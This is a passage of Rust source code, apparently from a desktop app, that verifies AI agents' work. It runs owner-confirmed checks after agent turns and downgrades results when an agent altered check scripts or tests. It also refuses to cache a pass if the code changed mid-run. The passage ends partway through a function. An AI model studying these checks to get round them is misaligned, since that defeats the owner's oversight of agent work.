//! Desk-verified proof for "Gotowe" (Done):
//! Desk itself discovers project checks, asks the owner to confirm them at most once per project
//! (shared across all worktrees and branches), compares script/config edits against the branch's
//! git `base_ref`, enforces the safety brake and "Smooth work" heavy-work limits, serializes Rust
//! compilations across worktrees, deduplicates subsumed checks, executes without secrets or GUI
//! windows, and persists tamper-proof results. Agents have no tool or write path into this module.

pub mod config;
pub mod discover;
pub mod fingerprint;
pub mod runner;
pub mod test_audit;

use config::{
    ConfigStore, ConfirmedCheck, ScriptChange, applicable_checks, detect_script_changes,
    expand_command_clauses, git_toplevel, resolve_run_dir,
};
use discover::{DiscoveredCheck, discover_checks};
use fingerprint::{CodeState, snapshot};
use runner::{CheckStatus, DEFAULT_TIMEOUT_SECS, NotRunReason, canonical_key, execute};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;
use tauri::{AppHandle, Emitter, Manager, Runtime, State};
use test_audit::{TestAudit, audit_tests};

pub const EVENT: &str = "proof://changed";
const MAX_STORED_RUNS: usize = 200;
const SLOT_WAIT_POLL: Duration = Duration::from_millis(120);

/// Owner setting in Options → Agents controlling when Desk runs confirmed checks.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum ProofMode {
    /// Default ("Sprawdzaj sam"): runs confirmed checks automatically after turns that changed
    /// files; modified check scripts still run and produce `"passedWithWarning"` (never plain green).
    #[default]
    Auto,
    /// ("Pytaj, gdy zmieni się sprawdzenie"): runs unchanged checks automatically, pauses checks
    /// whose script/config changed in this work until the owner clicks run on the card.
    Ask,
    /// ("Tylko na przycisk"): runs checks only when the owner clicks the button on the card.
    Manual,
}

impl ProofMode {
    pub fn parse(raw: &str) -> Self {
        match raw.trim().to_ascii_lowercase().as_str() {
            "ask" => Self::Ask,
            "manual" => Self::Manual,
            _ => Self::Auto,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Auto => "auto",
            Self::Ask => "ask",
            Self::Manual => "manual",
        }
    }
}

/// One check entry inside a `ProofRun`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofCheckRun {
    pub id: String,
    pub name: String,
    pub command: String,
    pub source: String,
    pub cwd: String,
    pub status: CheckStatus,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub duration_ms: u64,
    pub output: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub not_run_reason: Option<NotRunReason>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub waiting_reason: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub script_change: Option<ScriptChange>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub covered_by: Option<String>,
    pub finished_at_ms: Option<i64>,
}

/// Complete verification run bound to one exact `code_state`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofRun {
    pub run_id: String,
    pub project_root: String,
    pub cwd: String,
    pub code_state: CodeState,
    pub started_at_ms: i64,
    pub finished_at_ms: Option<i64>,
    pub checks: Vec<ProofCheckRun>,
}

impl ProofRun {
    pub fn is_active(&self) -> bool {
        self.checks
            .iter()
            .any(|c| matches!(c.status, CheckStatus::Running | CheckStatus::Queued))
    }

    pub fn overall(&self, stale: bool) -> &'static str {
        if self.is_active() {
            return "running";
        }
        if stale {
            return "stale";
        }
        if self.checks.is_empty() {
            return "notRun";
        }
        if self.checks.iter().any(|c| c.status == CheckStatus::Failed) {
            return "failed";
        }
        if self.checks.iter().any(|c| c.status == CheckStatus::Aborted) {
            return "aborted";
        }
        if self.checks.iter().all(|c| c.status == CheckStatus::Passed) {
            if self.checks.iter().any(|c| c.script_change.is_some()) {
                return "passedWithWarning";
            }
            return "passed";
        }
        "notRun"
    }
}

/// What the Desk window receives for a folder/project.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProofView {
    pub project_root: String,
    pub cwd: String,
    pub code_state: CodeState,
    pub discovered: Vec<DiscoveredCheck>,
    pub confirmed: Vec<ConfirmedCheck>,
    /// Newly discovered commands not present when checks were confirmed (proposed without blocking).
    pub proposed: Vec<DiscoveredCheck>,
    pub needs_confirmation: bool,
    pub script_changes: BTreeMap<String, ScriptChange>,
    pub run: Option<ProofRun>,
    pub stale: bool,
    /// "passed" | "passedWithWarning" | "failed" | "running" | "aborted" | "stale" | "notRun"
    pub overall: &'static str,
    /// Informational audit of existing tests modified, removed, or disabled in git diff. Never blocks `overall`.
    pub test_audit: TestAudit,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
struct RunsStore {
    runs: Vec<ProofRun>,
}

/// Abstraction over "Smooth work" heavy test slots + window notification, so unit tests run without Tauri.
pub trait Host: Send + Sync + 'static {
    fn try_take_slot(&self, id: &str, owner: &str) -> Result<(), crate::heavy::Reason>;
    fn release_slot(&self, id: &str);
    fn changed(&self, cwd: &str);
}

struct TauriHost {
    app: AppHandle,
}

impl Host for TauriHost {
    fn try_take_slot(&self, id: &str, owner: &str) -> Result<(), crate::heavy::Reason> {
        if let Some(guard) = self.app.try_state::<crate::thermal::Guard>() {
            guard.try_take_desk_test(id, owner)
        } else {
            Ok(())
        }
    }

    fn release_slot(&self, id: &str) {
        if let Some(guard) = self.app.try_state::<crate::thermal::Guard>() {
            guard.release_desk_test(id);
        }
    }

    fn changed(&self, cwd: &str) {
        let _ = self.app.emit_to("main", EVENT, cwd);
    }
}

#[derive(Clone, Debug)]
struct TurnBaseline {
    fingerprint: String,
    head: Option<String>,
}

struct Inner {
    mode: ProofMode,
    config: ConfigStore,
    runs: Vec<ProofRun>,
    /// Active cancel tokens keyed by canonical cwd.
    active: HashMap<String, Arc<AtomicBool>>,
    /// Code baseline at the start of an active agent turn, keyed by `(session_slug, cwd_key)`.
    turns: HashMap<(String, String), TurnBaseline>,
}

pub struct ProofEngine {
    support_dir: PathBuf,
    config_path: PathBuf,
    runs_path: PathBuf,
    timeout: Duration,
    host: Arc<dyn Host>,
    /// Computer-wide lock preventing concurrent Rust compilations across worktrees inside `proof`.
    rust_lock: Mutex<()>,
    inner: Mutex<Inner>,
}

pub struct AppProof(pub Arc<ProofEngine>);

fn reason_label(reason: crate::heavy::Reason) -> String {
    match reason {
        crate::heavy::Reason::Full { used, limit } => tr!(
            format!("Czeka w kolejce „Płynnej pracy” ({used}/{limit} testów w toku)."),
            format!("Waiting in Smooth work queue ({used}/{limit} tests running).")
        ),
        crate::heavy::Reason::Power => tr!(
            "Wstrzymane: włączono „Potrzebuję mocy”.",
            "Paused: \"I need the power\" is on."
        )
        .into(),
        crate::heavy::Reason::Hot => tr!(
            "Wstrzymane: komputer jest za gorący.",
            "Paused: the computer is too hot."
        )
        .into(),
        crate::heavy::Reason::Memory => tr!(
            "Wstrzymane: mało wolnej pamięci RAM.",
            "Paused: low free memory."
        )
        .into(),
    }
}

impl ProofEngine {
    pub fn new(support_dir: PathBuf, host: Arc<dyn Host>) -> Self {
        Self::with_timeout(support_dir, host, Duration::from_secs(DEFAULT_TIMEOUT_SECS))
    }

    pub fn with_timeout(support_dir: PathBuf, host: Arc<dyn Host>, timeout: Duration) -> Self {
        let config_path = support_dir.join("proof-config.json");
        let runs_path = support_dir.join("proof-runs.json");
        let config = ConfigStore::load(&config_path);
        let mut runs: Vec<ProofRun> = std::fs::read(&runs_path)
            .ok()
            .and_then(|b| serde_json::from_slice::<RunsStore>(&b).ok())
            .map(|s| s.runs)
            .unwrap_or_default();
        // Any run that was mid-flight when Desk exited is marked aborted so it never hangs forever.
        for run in &mut runs {
            for check in &mut run.checks {
                if matches!(check.status, CheckStatus::Running | CheckStatus::Queued) {
                    check.status = CheckStatus::Aborted;
                    check.waiting_reason = None;
                }
            }
            if run.finished_at_ms.is_none() {
                run.finished_at_ms = Some(run.started_at_ms);
            }
        }
        Self {
            support_dir,
            config_path,
            runs_path,
            timeout,
            host,
            rust_lock: Mutex::new(()),
            inner: Mutex::new(Inner {
                mode: ProofMode::Auto,
                config,
                runs,
                active: HashMap::new(),
                turns: HashMap::new(),
            }),
        }
    }

    pub fn set_mode(&self, mode: ProofMode) {
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        g.mode = mode;
    }

    pub fn mode(&self) -> ProofMode {
        self.inner.lock().unwrap_or_else(|e| e.into_inner()).mode
    }

    fn save_runs(&self, runs: &[ProofRun]) {
        let store = RunsStore { runs: runs.to_vec() };
        if let Ok(bytes) = serde_json::to_vec(&store) {
            let _ = crate::accounts::write_atomic(&self.runs_path, &bytes);
        }
    }

    fn project_root_key(cwd: &Path) -> String {
        let base = git_toplevel(cwd).unwrap_or_else(|| cwd.to_path_buf());
        canonical_key(&crate::discovery::project_of(&base))
    }

    /// Read-only view of verification checks, script changes, proposed commands, and latest run for `cwd`.
    pub fn view(&self, cwd: &Path, base_ref: Option<&str>) -> ProofView {
        let cwd_key = canonical_key(cwd);
        let project_root = Self::project_root_key(cwd);
        let code_state = snapshot(cwd);
        let discovered = discover_checks(cwd);

        let (all_confirmed, proposed, latest_run) = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let confirmed = g.config.confirmed_for(&project_root);
            let proposed = g.config.proposed_for(&project_root, cwd, base_ref, &discovered);
            // Prefer exact match for current fingerprint, otherwise newest run for this cwd.
            let run = g
                .runs
                .iter()
                .rev()
                .find(|r| r.cwd == cwd_key && r.code_state.fingerprint == code_state.fingerprint)
                .or_else(|| g.runs.iter().rev().find(|r| r.cwd == cwd_key))
                .cloned();
            (confirmed, proposed, run)
        };

        let needs_confirmation = all_confirmed.is_empty() && !discovered.is_empty();
        let confirmed = if all_confirmed.is_empty() {
            all_confirmed
        } else {
            applicable_checks(&all_confirmed, &discovered, cwd, base_ref)
        };

        let mut script_changes = BTreeMap::new();
        for check in &confirmed {
            if let Some(change) = detect_script_changes(check, cwd, base_ref) {
                script_changes.insert(check.id.clone(), change);
            }
        }
        let stale = latest_run
            .as_ref()
            .is_some_and(|r| !r.is_active() && r.code_state.fingerprint != code_state.fingerprint);
        let overall = match &latest_run {
            Some(run) => {
                let raw = run.overall(stale);
                if raw == "passed" && !script_changes.is_empty() {
                    "passedWithWarning"
                } else {
                    raw
                }
            }
            None => "notRun",
        };
        let test_audit = audit_tests(cwd, base_ref);

        ProofView {
            project_root,
            cwd: cwd_key,
            code_state,
            discovered,
            confirmed,
            proposed,
            needs_confirmation,
            script_changes,
            run: latest_run,
            stale,
            overall,
            test_audit,
        }
    }

    /// Owner confirms which discovered checks belong to this project (at most once per project,
    /// shared across all worktrees and branches).
    pub fn confirm(&self, cwd: &Path, check_ids: &[String]) -> Result<ProofView, String> {
        let project_root = Self::project_root_key(cwd);
        let discovered = discover_checks(cwd);
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.config.confirm_selection(&project_root, cwd, &discovered, check_ids);
            g.config.save(&self.config_path)?;
        }
        let cwd_key = canonical_key(cwd);
        self.host.changed(&cwd_key);
        Ok(self.view(cwd, None))
    }

    /// Human-triggered verification run from the ProofCard button (`proof_run`).
    /// Runs all confirmed checks for `cwd` (even in `Manual` or `Ask` mode); any check whose
    /// script or config changed in this work still carries `script_change` and results in
    /// `"passedWithWarning"` rather than plain green.
    pub fn run(self: &Arc<Self>, cwd: &Path, base_ref: Option<&str>, force: bool) -> Result<ProofView, String> {
        self.run_with_trigger(cwd, base_ref, force, true)
    }

    /// Automatic verification run triggered by Desk after an agent turn that changed files.
    /// Respects `ProofMode`:
    /// - `Manual`: does nothing.
    /// - `Ask`: runs unchanged checks, pauses modified-script checks with `NotRunReason::ScriptChanged`.
    /// - `Auto` (default): runs all confirmed checks, tagging modified-script checks with `script_change`
    ///   so the result is `"passedWithWarning"` (never plain green).
    pub fn run_auto(self: &Arc<Self>, cwd: &Path, base_ref: Option<&str>) -> Result<ProofView, String> {
        if self.mode() == ProofMode::Manual {
            return Ok(self.view(cwd, base_ref));
        }
        self.run_with_trigger(cwd, base_ref, false, false)
    }

    /// Records the code state at the start of an agent turn and cancels any stale in-flight proof run in `cwd`.
    pub fn on_turn_start(&self, cwd: &Path, session_slug: &str) {
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let cancelled = self.cancel(&cwd_canon);
        let state = snapshot(&cwd_canon);
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.turns.insert(
                (session_slug.to_string(), cwd_key.clone()),
                TurnBaseline {
                    fingerprint: state.fingerprint,
                    head: state.head,
                },
            );
        }
        if cancelled {
            self.host.changed(&cwd_key);
        }
    }

    /// Called from core when an agent turn ends (chat, subsession, or terminal).
    /// Runs confirmed checks automatically only when files actually changed during the turn.
    pub fn on_turn_end(
        self: &Arc<Self>,
        cwd: &Path,
        session_slug: &str,
        interrupted: bool,
        errored: bool,
    ) {
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let baseline = {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.turns.remove(&(session_slug.to_string(), cwd_key))
        };
        if interrupted || errored || self.mode() == ProofMode::Manual {
            return;
        }
        let now = snapshot(&cwd_canon);
        let files_changed = match &baseline {
            Some(b) => now.fingerprint != b.fingerprint,
            None => now.dirty,
        };
        if !files_changed {
            return;
        }
        let base_head = baseline.and_then(|b| b.head);
        let _ = self.run_auto(&cwd_canon, base_head.as_deref());
    }

    fn run_with_trigger(
        self: &Arc<Self>,
        cwd: &Path,
        base_ref: Option<&str>,
        force: bool,
        user_initiated: bool,
    ) -> Result<ProofView, String> {
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let project_root = Self::project_root_key(&cwd_canon);
        let code_state = snapshot(&cwd_canon);
        let discovered = discover_checks(&cwd_canon);

        let (mode, already_done, all_confirmed) = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let mode = g.mode;
            let reuse = g
                .runs
                .iter()
                .rev()
                .find(|r| r.cwd == cwd_key && r.code_state.fingerprint == code_state.fingerprint)
                .is_some_and(|existing| {
                    if existing.is_active() {
                        return true;
                    }
                    if force {
                        return false;
                    }
                    let has_paused_script_change = existing
                        .checks
                        .iter()
                        .any(|c| c.not_run_reason == Some(NotRunReason::ScriptChanged));
                    // When the user explicitly clicks run on a paused script-changed card, run it now.
                    if user_initiated && (has_paused_script_change || existing.overall(false) == "aborted") {
                        return false;
                    }
                    // Otherwise reuse any completed run for this exact fingerprint (including
                    // BrakeBlocked / ScriptChanged / Passed / PassedWithWarning / Failed) so
                    // auto-run never loops endlessly on the same code state.
                    existing.overall(false) != "aborted"
                });
            (mode, reuse, g.config.confirmed_for(&project_root))
        };

        let confirmed = applicable_checks(&all_confirmed, &discovered, &cwd_canon, base_ref);
        if already_done || confirmed.is_empty() {
            return Ok(self.view(&cwd_canon, base_ref));
        }

        // Cancel any previous run still active for this cwd (older code).
        self.cancel(&cwd_canon);

        let pause_on_script_change = !user_initiated && mode == ProofMode::Ask;
        let now = chrono::Utc::now().timestamp_millis();
        let run_id = format!("proof-{now}-{:06x}", rand::random::<u32>() & 0xff_ffff);

        let mut detected_changes: HashMap<String, ScriptChange> = HashMap::new();
        for check in &confirmed {
            if let Some(change) = detect_script_changes(check, &cwd_canon, base_ref) {
                detected_changes.insert(check.id.clone(), change);
            }
        }

        // Determine which checks would run vs pause, then compute subsumption relationships
        // (e.g. `pnpm check:rust` contains `cargo test` in `apps/desktop/src-tauri`).
        let runnable: Vec<&ConfirmedCheck> = confirmed
            .iter()
            .filter(|c| !(pause_on_script_change && detected_changes.contains_key(&c.id)))
            .collect();
        let covering = compute_covering_map(&runnable, &cwd_canon);

        let mut work_items: Vec<WorkItem> = Vec::new();
        let mut initial_checks: Vec<ProofCheckRun> = Vec::new();

        for check in confirmed {
            let change = detected_changes.get(&check.id).cloned();
            if pause_on_script_change && let Some(change) = change {
                initial_checks.push(ProofCheckRun {
                    id: check.id,
                    name: check.name,
                    command: check.command,
                    source: check.source,
                    cwd: check.cwd,
                    status: CheckStatus::NotRun,
                    exit_code: None,
                    timed_out: false,
                    duration_ms: 0,
                    output: tr!(
                        "Sprawdzenie zmienione w tej pracy — czeka na Twoje kliknięcie (ustawienie „Pytaj, gdy zmieni się sprawdzenie”).",
                        "Check modified in this work — waiting for your click (setting \"Ask when a check changes\")."
                    )
                    .into(),
                    not_run_reason: Some(NotRunReason::ScriptChanged),
                    waiting_reason: None,
                    script_change: Some(change),
                    covered_by: None,
                    finished_at_ms: Some(now),
                });
            } else {
                let covered_by_id = covering.get(&check.id).cloned();
                initial_checks.push(ProofCheckRun {
                    id: check.id.clone(),
                    name: check.name.clone(),
                    command: check.command.clone(),
                    source: check.source.clone(),
                    cwd: check.cwd.clone(),
                    status: CheckStatus::Queued,
                    exit_code: None,
                    timed_out: false,
                    duration_ms: 0,
                    output: String::new(),
                    not_run_reason: None,
                    waiting_reason: None,
                    script_change: change.clone(),
                    covered_by: None,
                    finished_at_ms: None,
                });
                work_items.push(WorkItem {
                    check,
                    initial_change: change,
                    covered_by_id,
                });
            }
        }

        // Order `work_items` so outer (covering) checks always execute before the inner checks they cover.
        work_items.sort_by_key(|item| usize::from(item.covered_by_id.is_some()));

        let all_blocked = work_items.is_empty();
        let fingerprint = code_state.fingerprint.clone();
        let base_owned = base_ref.map(String::from);
        let proof_run = ProofRun {
            run_id: run_id.clone(),
            project_root: project_root.clone(),
            cwd: cwd_key.clone(),
            code_state,
            started_at_ms: now,
            finished_at_ms: all_blocked.then_some(now),
            checks: initial_checks,
        };

        let cancel = Arc::new(AtomicBool::new(false));
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.runs.push(proof_run);
            if g.runs.len() > MAX_STORED_RUNS {
                let extra = g.runs.len() - MAX_STORED_RUNS;
                g.runs.drain(..extra);
            }
            if !all_blocked {
                g.active.insert(cwd_key.clone(), cancel.clone());
            }
            self.save_runs(&g.runs);
        }
        self.host.changed(&cwd_key);

        if !all_blocked {
            let engine = Arc::clone(self);
            let cwd_bg = cwd_canon.clone();
            let root_bg = PathBuf::from(&project_root);
            let _ = std::thread::Builder::new()
                .name("desk-proof".into())
                .spawn(move || {
                    engine.worker(
                        &run_id,
                        &cwd_key,
                        &root_bg,
                        &cwd_bg,
                        &fingerprint,
                        base_owned.as_deref(),
                        work_items,
                        cancel,
                    );
                });
        }

        Ok(self.view(&cwd_canon, base_ref))
    }

    #[allow(clippy::too_many_arguments)]
    fn worker(
        &self,
        run_id: &str,
        cwd_key: &str,
        project_root: &Path,
        cwd: &Path,
        fingerprint: &str,
        base_ref: Option<&str>,
        items: Vec<WorkItem>,
        cancel: Arc<AtomicBool>,
    ) {
        let mut outcomes: HashMap<String, (CheckStatus, String, Option<ScriptChange>)> = HashMap::new();

        for item in items {
            let check = item.check;
            // If covered by an outer check that already executed in this run, skip duplicate execution!
            if let Some(outer_id) = &item.covered_by_id
                && let Some((outer_status, outer_name, outer_change)) = outcomes.get(outer_id)
            {
                let done_at = chrono::Utc::now().timestamp_millis();
                match outer_status {
                    CheckStatus::Passed => {
                        let merged_change = item.initial_change.clone().or_else(|| outer_change.clone());
                        let note = tr!(
                            format!("Zawarte w „{outer_name}” — nie uruchamiano drugi raz."),
                            format!("Covered by \"{outer_name}\" — not run twice.")
                        );
                        self.update_check(run_id, &check.id, |c| {
                            c.status = CheckStatus::Passed;
                            c.exit_code = Some(0);
                            c.duration_ms = 0;
                            c.output = note;
                            c.covered_by = Some(outer_name.clone());
                            c.script_change = merged_change;
                            c.waiting_reason = None;
                            c.finished_at_ms = Some(done_at);
                        });
                        self.host.changed(cwd_key);
                        continue;
                    }
                    CheckStatus::Failed | CheckStatus::Aborted => {
                        let next_status = if *outer_status == CheckStatus::Aborted {
                            CheckStatus::Aborted
                        } else {
                            CheckStatus::NotRun
                        };
                        self.update_check(run_id, &check.id, |c| {
                            c.status = next_status;
                            c.covered_by = Some(outer_name.clone());
                            c.waiting_reason = None;
                            c.finished_at_ms = Some(done_at);
                        });
                        self.host.changed(cwd_key);
                        continue;
                    }
                    // Outer check was NotRun (e.g. blocked by brake): fall through and run `inner` directly.
                    _ => {}
                }
            }

            let needs_rust_lock = check_involves_rust(&check, cwd);
            let mut rust_guard = None;
            if needs_rust_lock {
                loop {
                    if cancel.load(Ordering::SeqCst) {
                        break;
                    }
                    match self.rust_lock.try_lock() {
                        Ok(guard) => {
                            rust_guard = Some(guard);
                            break;
                        }
                        Err(_) => {
                            self.update_check(run_id, &check.id, |c| {
                                c.status = CheckStatus::Queued;
                                c.waiting_reason = Some(
                                    tr!(
                                        "Czeka na zakończenie kompilacji Rusta w innej sesji.",
                                        "Waiting for a Rust build in another session to finish."
                                    )
                                    .into(),
                                );
                            });
                            self.host.changed(cwd_key);
                            std::thread::sleep(SLOT_WAIT_POLL);
                        }
                    }
                }
                if rust_guard.is_none() {
                    self.update_check(run_id, &check.id, |c| {
                        c.status = CheckStatus::Aborted;
                        c.waiting_reason = None;
                        c.finished_at_ms = Some(chrono::Utc::now().timestamp_millis());
                    });
                    self.host.changed(cwd_key);
                    outcomes.insert(check.id.clone(), (CheckStatus::Aborted, check.name.clone(), None));
                    continue;
                }
            }

            let slot_id = format!("{run_id}:{}", check.id);
            // Wait for "Smooth work" heavy test slot, unless cancelled.
            let mut acquired = false;
            loop {
                if cancel.load(Ordering::SeqCst) {
                    break;
                }
                match self.host.try_take_slot(&slot_id, cwd_key) {
                    Ok(()) => {
                        acquired = true;
                        break;
                    }
                    Err(reason) => {
                        self.update_check(run_id, &check.id, |c| {
                            c.status = CheckStatus::Queued;
                            c.waiting_reason = Some(reason_label(reason));
                        });
                        self.host.changed(cwd_key);
                        std::thread::sleep(SLOT_WAIT_POLL);
                    }
                }
            }

            if !acquired {
                drop(rust_guard);
                self.update_check(run_id, &check.id, |c| {
                    c.status = CheckStatus::Aborted;
                    c.waiting_reason = None;
                    c.finished_at_ms = Some(chrono::Utc::now().timestamp_millis());
                });
                self.host.changed(cwd_key);
                outcomes.insert(check.id.clone(), (CheckStatus::Aborted, check.name.clone(), None));
                continue;
            }

            self.update_check(run_id, &check.id, |c| {
                c.status = CheckStatus::Running;
                c.waiting_reason = None;
            });
            self.host.changed(cwd_key);

            let run_dir = resolve_run_dir(cwd, &check.cwd);
            let expected_change = item.initial_change.clone();
            let mut unexpected_queue_change = None;
            let mut res = execute(
                project_root,
                &run_dir,
                &self.support_dir,
                &check.command,
                self.timeout,
                cancel.clone(),
                || {
                    let same_code = snapshot(cwd).fingerprint == fingerprint;
                    let now_change = detect_script_changes(&check, cwd, base_ref);
                    if now_change != expected_change {
                        unexpected_queue_change = now_change;
                        return false;
                    }
                    same_code
                },
            );
            self.host.release_slot(&slot_id);
            drop(rust_guard);

            let post_change = detect_script_changes(&check, cwd, base_ref);
            // Never cache success for the original version if files or scripts changed while the test ran.
            if res.status == CheckStatus::Passed
                && (snapshot(cwd).fingerprint != fingerprint || post_change != expected_change)
            {
                res.status = CheckStatus::Aborted;
            }

            let done_at = chrono::Utc::now().timestamp_millis();
            let final_change = unexpected_queue_change.clone().or(post_change).or(expected_change);
            let final_status = if unexpected_queue_change.is_some() {
                CheckStatus::NotRun
            } else {
                res.status
            };
            self.update_check(run_id, &check.id, |c| {
                if let Some(change) = unexpected_queue_change {
                    c.status = CheckStatus::NotRun;
                    c.not_run_reason = Some(NotRunReason::ScriptChanged);
                    c.script_change = Some(change);
                    c.waiting_reason = None;
                    c.finished_at_ms = Some(done_at);
                    return;
                }
                c.status = res.status;
                c.exit_code = res.exit_code;
                c.timed_out = res.timed_out;
                c.duration_ms = res.duration_ms;
                c.output = res.output;
                c.not_run_reason = res.not_run_reason;
                c.script_change = final_change.clone();
                c.waiting_reason = None;
                c.finished_at_ms = Some(done_at);
            });
            outcomes.insert(check.id.clone(), (final_status, check.name.clone(), final_change));
            self.host.changed(cwd_key);
        }

        let finished_at = chrono::Utc::now().timestamp_millis();
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            if let Some(run) = g.runs.iter_mut().find(|r| r.run_id == run_id) {
                run.finished_at_ms = Some(finished_at);
            }
            if g.active.get(cwd_key).is_some_and(|tok| Arc::ptr_eq(tok, &cancel)) {
                g.active.remove(cwd_key);
            }
            self.save_runs(&g.runs);
        }
        self.host.changed(cwd_key);
    }

    fn update_check(&self, run_id: &str, check_id: &str, f: impl FnOnce(&mut ProofCheckRun)) {
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(run) = g.runs.iter_mut().find(|r| r.run_id == run_id)
            && let Some(check) = run.checks.iter_mut().find(|c| c.id == check_id)
        {
            f(check);
            self.save_runs(&g.runs);
        }
    }

    /// Cancels an active verification run in `cwd`.
    pub fn cancel(&self, cwd: &Path) -> bool {
        let cwd_key = canonical_key(cwd);
        let token = self
            .inner
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .active
            .get(&cwd_key)
            .cloned();
        if let Some(tok) = token {
            tok.store(true, Ordering::SeqCst);
            true
        } else {
            false
        }
    }

    /// Cancels all active runs when Desk shuts down.
    pub fn shutdown(&self) {
        let tokens: Vec<Arc<AtomicBool>> = self
            .inner
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .active
            .values()
            .cloned()
            .collect();
        for tok in tokens {
            tok.store(true, Ordering::SeqCst);
        }
    }
}

struct WorkItem {
    check: ConfirmedCheck,
    initial_change: Option<ScriptChange>,
    covered_by_id: Option<String>,
}

/// True when `check` invokes `cargo`/`rustc` directly or via a project script in a Rust workspace.
fn check_involves_rust(check: &ConfirmedCheck, cwd: &Path) -> bool {
    if check.source == "Cargo.toml" {
        return true;
    }
    let run_dir = resolve_run_dir(cwd, &check.cwd);
    let clauses = expand_command_clauses(&check.command, &run_dir);
    for (dir, clause) in &clauses {
        let first = clause.split_whitespace().next().unwrap_or_default();
        let prog = Path::new(first).file_stem().and_then(|s| s.to_str()).unwrap_or(first);
        if matches!(prog, "cargo" | "rustc" | "clippy-driver" | "rustup") {
            return true;
        }
        if clause.contains("scripts/check.mjs") && !clause.contains("--only js") {
            let p = Path::new(dir);
            if p.join("Cargo.toml").is_file() || p.join("apps/desktop/src-tauri/Cargo.toml").is_file() {
                return true;
            }
        }
    }
    false
}

/// Maps `inner_check.id -> outer_check.id` whenever `outer` executes every clause of `inner`
/// (e.g. `pnpm check:rust` running `cd apps/desktop/src-tauri && cargo check && cargo test`
/// covers `cargo test` in `apps/desktop/src-tauri`).
fn compute_covering_map(checks: &[&ConfirmedCheck], cwd: &Path) -> HashMap<String, String> {
    let expanded: Vec<(&ConfirmedCheck, Vec<(String, String)>)> = checks
        .iter()
        .map(|c| {
            let dir = resolve_run_dir(cwd, &c.cwd);
            (*c, expand_command_clauses(&c.command, &dir))
        })
        .collect();

    let mut out = HashMap::new();
    for (inner_idx, (inner, inner_clauses)) in expanded.iter().enumerate() {
        if inner_clauses.is_empty() {
            continue;
        }
        for (outer_idx, (outer, outer_clauses)) in expanded.iter().enumerate() {
            if inner_idx == outer_idx || outer_clauses.is_empty() {
                continue;
            }
            // Prevent circular covering if an already-covered check would cover its own parent.
            if out.get(&outer.id).is_some_and(|id| id == &inner.id) {
                continue;
            }
            let all_covered = inner_clauses.iter().all(|(in_dir, in_cmd)| {
                outer_clauses
                    .iter()
                    .any(|(out_dir, out_cmd)| out_dir == in_dir && clause_covers(out_cmd, in_cmd))
            });
            if !all_covered {
                continue;
            }
            let mutual = outer_clauses.iter().all(|(out_dir, out_cmd)| {
                inner_clauses
                    .iter()
                    .any(|(in_dir, in_cmd)| in_dir == out_dir && clause_covers(in_cmd, out_cmd))
            });
            if !mutual || outer_idx < inner_idx {
                out.insert(inner.id.clone(), outer.id.clone());
                break;
            }
        }
    }
    out
}

fn clause_covers(outer_cmd: &str, inner_cmd: &str) -> bool {
    let norm = |s: &str| s.split_whitespace().collect::<Vec<_>>().join(" ");
    let out_n = norm(outer_cmd);
    let in_n = norm(inner_cmd);
    if out_n == in_n {
        return true;
    }
    if out_n == "cargo test"
        && matches!(in_n.as_str(), "cargo test --lib" | "cargo check" | "cargo test --bins")
    {
        return true;
    }
    if out_n.ends_with("scripts/check.mjs --full")
        && (in_n.ends_with("scripts/check.mjs") || in_n.ends_with("scripts/check-versions.mjs"))
    {
        return true;
    }
    false
}

pub fn setup(app: &AppHandle, support: &Path, initial_mode: &str) {
    let host = Arc::new(TauriHost { app: app.clone() });
    let engine = ProofEngine::new(support.to_path_buf(), host);
    engine.set_mode(ProofMode::parse(initial_mode));
    app.manage(AppProof(Arc::new(engine)));
}

// --------------------------------------------------------- Lifecycle hooks ----

fn resolve_session_cwd<R: Runtime>(app: &AppHandle<R>, session_or_chat_id: &str) -> Option<(String, PathBuf)> {
    let slug = crate::front::canonical_session_slug(session_or_chat_id);
    if slug.is_empty() {
        return None;
    }
    let app_state = app.try_state::<crate::App>()?;
    let chats = app.try_state::<crate::chat::Chats>()?;
    let tile = app_state
        .tiles(&chats)
        .into_iter()
        .find(|t| t.info.slug == slug)?;
    if tile.info.path.is_empty() {
        return None;
    }
    Some((slug, PathBuf::from(tile.info.path)))
}

pub fn on_chat_turn_start<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
) {
